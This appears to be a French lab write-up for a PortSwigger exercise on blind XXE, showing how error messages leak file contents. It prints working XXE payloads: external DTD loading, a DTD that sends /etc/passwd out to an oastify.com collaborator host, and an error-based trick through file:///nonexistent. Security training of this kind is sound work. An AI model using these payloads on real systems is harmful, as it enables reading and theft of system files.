---
icon: file-code
---

# XXE aveugle — filtrage de données via messages d'erreur

### Exploiting blind XXE to retrieve data via error messages

{% embed url="https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages" %}

Laboratoire : la fonctionnalité _Check stock_ analyse un XML sans afficher directement la réponse. L’objectif est exploiter une entité externe (DTD hébergée sur un serveur d’exploit) pour provoquer une erreur qui fera apparaître, dans le message d’exception, le contenu du fichier `/etc/passwd`. On utilise la technique consistant à forcer le parser à inclure le contenu de fichier dans une URI inexistante afin que l’exception révèle ce contenu.

* Le point d’entrée parse du XML mais ne renvoie pas le résultat normalement.
* Le serveur autorise l’inclusion d’un DTD externe (hébergé sur le domaine de l’exploit).
* Le message d’erreur du parser contient suffisamment d’informations pour que, si le DTD provoque une référence mal formée incluant le contenu d’un fichier, ce contenu apparaisse dans l’exception.

#### Charger un DTD externe hébergé sur le serveur d’exploit en ajoutant une déclaration `DOCTYPE` pointant vers l’URL de l’exploit server :

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://qf9v476vsapx2mqf01es1v7cu30xoncc.oastify.com"> %myFile;]>
<stockCheck>
<productId>
2
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{B6835883-87A0-49C4-82E3-FC50A3425D1A}.png" alt=""><figcaption></figcaption></figure>

Le parser retourne une erreur du type :\
`XML parser exited with error: org.xml.sax.SAXParseException; systemId: https://qf9v476...; lineNumber: 1; columnNumber: 2; The markup declarations ... must be well-formed.`

2. Tentative directe pour lister `/etc/passwd` (problème : trop de lignes) :

```xml
<!ENTITY % file SYSTEM "file:////etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://rrmwg8iw4b1yen2gc2qtdwjd64c00qof.oastify.com/?content=%file;'>">
%eval;
%exfil;
```

<figure><img src="../../.gitbook/assets/{5B84651A-EFC5-4877-93A0-DD0F6E71C5D3}.png" alt=""><figcaption></figcaption></figure>

3. Technique utilisée avec contexte d’erreur — insérer le contenu du fichier dans une référence impossible pour forcer le parser à l’afficher dans l’exception :

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

En déclenchant la référence vers `file:///nonexistent/%file;`, le parser génère une exception contenant le texte de la ressource incluse (`/etc/passwd`), ce qui permet d’exfiltrer le contenu malgré l’absence d’un retour normal dans la fonctionnalité.

<figure><img src="../../.gitbook/assets/{E1882B4A-229B-4C50-B42F-AD4ABC5C93B3}.png" alt=""><figcaption></figcaption></figure>
